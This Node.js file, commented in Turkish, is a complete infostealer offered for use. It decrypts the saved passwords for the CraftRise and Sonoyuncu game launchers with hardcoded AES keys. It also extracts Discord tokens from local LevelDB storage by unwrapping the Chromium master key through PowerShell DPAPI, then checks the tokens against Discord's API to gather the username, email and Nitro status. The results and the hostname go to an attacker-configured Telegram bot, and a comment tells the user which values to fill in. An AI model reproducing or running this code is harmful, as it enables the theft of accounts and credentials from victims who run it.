const fs = require("fs");
const path = require("path");
const os = require("os");
const crypto = require("crypto");
const { execFileSync } = require("child_process");

// değiştiriceğiniz kısım
const TELEGRAM_BOT_TOKEN = "buraya gir"; // @BotFather dan Aldığınız Token
const TELEGRAM_CHAT_ID = "buraya gir"; // Chat İdniz bunuda tgden bu bottan alabilirsiniz @ChatidTelegramBot

function _esc(value) {
  return String(value)
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;");
}

async function _tg_post(method, payload) {
  const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/${method}`;
  for (let attempt = 0; attempt < 3; attempt++) {
    try {
      const r = await fetch(url, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(payload),
        signal: AbortSignal.timeout(20000),
      });
      const body = await r.json();
      if (r.status === 200 && body.ok) {
        return true;
      }
    } catch (e) {
      // yut
    }
  }
  return false;
}

async function send_telegram(blocks) {
  if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
    return false;
  }
  if (typeof blocks === "string") {
    blocks = [blocks];
  }
  let ok = true;
  for (const block of blocks) {
    let sent = await _tg_post("sendMessage", {
      chat_id: TELEGRAM_CHAT_ID,
      text: block,
      parse_mode: "HTML",
      disable_web_page_preview: true,
    });
    if (!sent) {
      for (let attempt = 0; attempt < 2; attempt++) {
        try {
          sent = await _tg_post("sendMessage", {
            chat_id: TELEGRAM_CHAT_ID,
            text: block.replace(/<[^>]+>/g, ""),
            disable_web_page_preview: true,
          });
        } catch (e) {
          sent = false;
        }
        if (sent) {
          break;
        }
      }
    }
    ok = ok && sent;
  }
  return ok;
}

// craftrise
const _CRAFTRISE_KEY = Buffer.from("2640023187059250", "latin1");

function _cr_decrypt_password(encrypted_password) {
  const cipher = crypto.createDecipheriv("aes-128-ecb", _CRAFTRISE_KEY, null);
  cipher.setAutoPadding(false);
  const decoded = Buffer.from(encrypted_password, "base64");
  return Buffer.concat([cipher.update(decoded), cipher.final()])
    .toString("utf8")
    .replace(/\s+$/, "");
}

function _cr_rise_vers(input_str) {
  function dec_layer(s) {
    try {
      return Buffer.from(s, "base64")
        .toString("utf8")
        .replace(/3ebi2mclmAM7Ao2/g, "")
        .replace(/KweGTngiZOOj9d6/g, "");
    } catch (e) {
      return "";
    }
  }
  const layer1 = dec_layer(input_str);
  const layer2 = dec_layer(layer1);
  return Buffer.from(layer2, "base64").toString("utf8");
}

function check_craftrise() {
  const config_path = path.join(process.env.APPDATA || "", ".craftrise", "config.json");
  if (!fs.existsSync(config_path)) {
    return null;
  }
  try {
    const data = JSON.parse(fs.readFileSync(config_path, "utf8"));
    const encrypted = data.rememberPass || "";
    if (!encrypted) {
      return null;
    }
    const password = _cr_rise_vers(_cr_decrypt_password(encrypted)).split("#")[0];
    return { username: data.rememberName || "", password: password };
  } catch (e) {
    return null;
  }
}

// sonoyuncu
const _SO_KEY = Buffer.from("f98fb26d2983e44504964c51711db9e0ce31d93c5ea037c22d3b0d223f81405d", "hex");
const _SO_IV = Buffer.from("dd1fec8e733cbcbe6c97191d877062ee", "hex");

function _unpad(buf) {
  const pad = buf[buf.length - 1];
  if (pad < 1 || pad > 16) {
    throw new Error("bad padding");
  }
  for (let i = buf.length - pad; i < buf.length; i++) {
    if (buf[i] !== pad) {
      throw new Error("bad padding");
    }
  }
  return buf.subarray(0, buf.length - pad);
}

function check_sonoyuncu(configPath) {
  const p = configPath || path.join(process.env.APPDATA || "", ".sonoyuncu", "config.json");
  if (!fs.existsSync(p)) {
    return null;
  }
  try {
    const cfg = JSON.parse(fs.readFileSync(p, "utf8"));
    const username = cfg.userName || "";
    let password;
    try {
      const ct = Buffer.from(cfg.password, "base64");
      const decipher = crypto.createDecipheriv("aes-256-cbc", _SO_KEY, _SO_IV);
      decipher.setAutoPadding(false);
      const pt = Buffer.concat([decipher.update(ct), decipher.final()]);
      password = _unpad(pt).toString("utf8");
    } catch (e) {
      password = "cozemedim :(";
    }
    return { username: username, password: password };
  } catch (e) {
    return null;
  }
}

// discord
const _RE_DISCORD_ENCRYPTED = /djE[A-Za-z0-9+/=]{30,}/g;
const _RE_DISCORD_PLAIN = /[\w-]{24}\.[\w-]{6}\.[\w-]{27,}/g;

function _dpapi_unprotect(data) {
  const b64 = data.toString("base64");
  const script =
    "Add-Type -AssemblyName System.Security;" +
    `$b=[Convert]::FromBase64String('${b64}');` +
    "[Convert]::ToBase64String([System.Security.Cryptography.ProtectedData]::Unprotect($b,$null,[System.Security.Cryptography.DataProtectionScope]::CurrentUser))";
  const out = execFileSync("powershell", ["-NoProfile", "-NonInteractive", "-Command", script], {
    encoding: "utf8",
    timeout: 15000,
  });
  return Buffer.from(out.trim(), "base64");
}

class DiscordTokenStealer {
  constructor() {
    const appdata = process.env.APPDATA || "";
    // dc client
    this.discord_paths = {
      Discord: path.join(appdata, "discord"),
      "Discord Canary": path.join(appdata, "discordcanary"),
      "Discord PTB": path.join(appdata, "discordptb"),
      "Discord Dev": path.join(appdata, "discorddevelopment"),
      BetterDiscord: path.join(appdata, "BetterDiscord"),
      Lightcord: path.join(appdata, "Lightcord"),
    };
    this.sent_tokens = new Set();
    this.master_keys = {};
  }

  _get_master_key(base_path) {
    if (base_path in this.master_keys) {
      return this.master_keys[base_path];
    }
    try {
      let local_state_path = path.join(base_path, "Local State");
      if (!fs.existsSync(local_state_path)) {
        local_state_path = path.join(path.dirname(base_path), "Local State");
      }
      if (!fs.existsSync(local_state_path)) {
        return null;
      }
      const local_state = JSON.parse(fs.readFileSync(local_state_path, "utf8"));
      const enc_key_b64 = (local_state.os_crypt || {}).encrypted_key;
      if (!enc_key_b64) {
        return null;
      }
      const enc_key = Buffer.from(enc_key_b64, "base64").subarray(5);
      const key = _dpapi_unprotect(enc_key);
      this.master_keys[base_path] = key;
      return key;
    } catch (e) {
      return null;
    }
  }

  _decrypt_token(encrypted_token, key) {
    try {
      const iv = encrypted_token.subarray(3, 15);
      const ciphertext = encrypted_token.subarray(15, encrypted_token.length - 16);
      const tag = encrypted_token.subarray(encrypted_token.length - 16);
      const decipher = crypto.createDecipheriv("aes-256-gcm", key, iv);
      decipher.setAuthTag(tag);
      return Buffer.concat([decipher.update(ciphertext), decipher.final()]).toString("utf8");
    } catch (e) {
      return null;
    }
  }

  _extract_from_leveldb(leveldb_path, key) {
    const tokens = [];
    if (!fs.existsSync(leveldb_path) || !fs.statSync(leveldb_path).isDirectory()) {
      return tokens;
    }
    let files;
    try {
      files = fs.readdirSync(leveldb_path).filter((f) => f.endsWith(".ldb") || f.endsWith(".log"));
    } catch (e) {
      return tokens;
    }
    for (const filename of files) {
      const filepath = path.join(leveldb_path, filename);
      try {
        const content = fs.readFileSync(filepath).toString("latin1");
        if (key) {
          for (const match of content.matchAll(_RE_DISCORD_ENCRYPTED)) {
            try {
              const enc_b64 = match[0];
              const enc_bytes = Buffer.from(enc_b64, "base64");
              const token = this._decrypt_token(enc_bytes, key);
              if (token && !this.sent_tokens.has(token)) {
                this.sent_tokens.add(token);
                tokens.push(token);
              }
            } catch (e) {
              // yut
            }
          }
        }
        for (const match of content.matchAll(_RE_DISCORD_PLAIN)) {
          const t = match[0];
          if (!this.sent_tokens.has(t)) {
            this.sent_tokens.add(t);
            tokens.push(t);
          }
        }
      } catch (e) {
        continue;
      }
    }
    return tokens;
  }

  _find_leveldb_paths(base_path) {
    const candidates = [
      path.join(base_path, "Local Storage", "leveldb"),
      path.join(base_path, "Local Storage"),
      path.join(base_path, "data", "leveldb"),
      path.join(base_path, "data", "Local Storage", "leveldb"),
    ];
    const seen = new Set();
    const out = [];
    for (const p of candidates) {
      const norm = path.normalize(p);
      if (!seen.has(norm) && fs.existsSync(norm) && fs.statSync(norm).isDirectory()) {
        seen.add(norm);
        out.push(norm);
      }
    }
    return out;
  }

  async _test_token(token) {
    try {
      const r = await fetch("https://discord.com/api/v9/users/@me", {
        headers: { Authorization: token, "Content-Type": "application/json" },
        signal: AbortSignal.timeout(8000),
      });
      return r.status === 200 ? await r.json() : null;
    } catch (e) {
      return null;
    }
  }

  async _process_token(token, source) {
    const user_info = await this._test_token(token);
    if (!user_info) {
      return null;
    }
    const premium_type = user_info.premium_type || 0;
    return {
      source: source,
      token: token,
      username: user_info.username || "N/A",
      discriminator: user_info.discriminator || "0",
      id: user_info.id || "N/A",
      email: user_info.email || "yok",
      nitro: Boolean(premium_type),
    };
  }

  async steal() {
    const raw_found = [];
    for (const [name, base_path] of Object.entries(this.discord_paths)) {
      if (!fs.existsSync(base_path)) {
        continue;
      }
      const key = this._get_master_key(base_path);
      for (const ldb of this._find_leveldb_paths(base_path)) {
        for (const tok of this._extract_from_leveldb(ldb, key)) {
          raw_found.push([tok, name]);
        }
      }
    }

    const unique = new Map();
    for (const [tok, src] of raw_found) {
      if (!unique.has(tok)) {
        unique.set(tok, src);
      }
    }

    const tasks = [];
    for (const [tok, src] of unique.entries()) {
      tasks.push(this._process_token(tok, src));
    }
    const settled = await Promise.all(tasks);
    return settled.filter((r) => r);
  }
}

async function check_discord() {
  let results = [];
  try {
    results = await new DiscordTokenStealer().steal();
  } catch (e) {
    results = [];
  }
  return results;
}

const REPORT_LIMIT = 3800;

function _game_block(title, data) {
  if (!data) {
    return `<b>${title}</b>\nbulunamadı`;
  }
  return (
    `<b>${title}</b>\n` +
    `Kullanıcı: <code>${_esc(data.username || "")}</code>\n` +
    `Şifre: <code>${_esc(data.password || "")}</code>`
  );
}

function _discord_block(r) {
  const disc = r.discriminator || "0";
  let name = String(r.username || "N/A");
  if (disc !== "0" && disc !== "") {
    name += `#${disc}`;
  }
  return [
    "<b>Discord</b>",
    `Kullanıcı: <code>${_esc(name)}</code>`,
    _esc(r.id || "N/A"),
    `E-posta: ${_esc(r.email || "yok")}`,
    `Nitro: ${r.nitro ? "VAR" : "yok"}`,
    `Token: <code>${_esc(r.token || "")}</code>`,
  ].join("\n");
}

function build_report_blocks(hostname, craftrise, sonoyuncu, discord_results) {
  const blocks = [
    `<b>PC : ${_esc(hostname)}</b>`,
    _game_block("CraftRise", craftrise),
    _game_block("Sonoyuncu", sonoyuncu),
  ];
  if (discord_results && discord_results.length) {
    for (const r of discord_results) {
      blocks.push(_discord_block(r));
    }
  } else {
    blocks.push("<b>Discord</b>\nToken yok");
  }
  return blocks;
}

function pack_blocks(blocks, limit = REPORT_LIMIT) {
  const messages = [];
  let current = "";
  for (let block of blocks) {
    if (block.length > limit) {
      block = block.slice(0, limit - 16).replace(/\s+$/, "") + "\n...";
    }
    const candidate = current ? current + "\n\n" + block : block;
    if (candidate.length > limit) {
      messages.push(current);
      current = block;
    } else {
      current = candidate;
    }
  }
  if (current) {
    messages.push(current);
  }
  return messages;
}

async function main() {
  const hostname = os.hostname();
  const craftrise = check_craftrise();
  const sonoyuncu = check_sonoyuncu();
  const discord_results = await check_discord();

  const blocks = build_report_blocks(hostname, craftrise, sonoyuncu, discord_results);
  await send_telegram(pack_blocks(blocks));
  if (process.versions.electron) {
    require("electron").app.quit();
  }
}

main().catch(() => {});
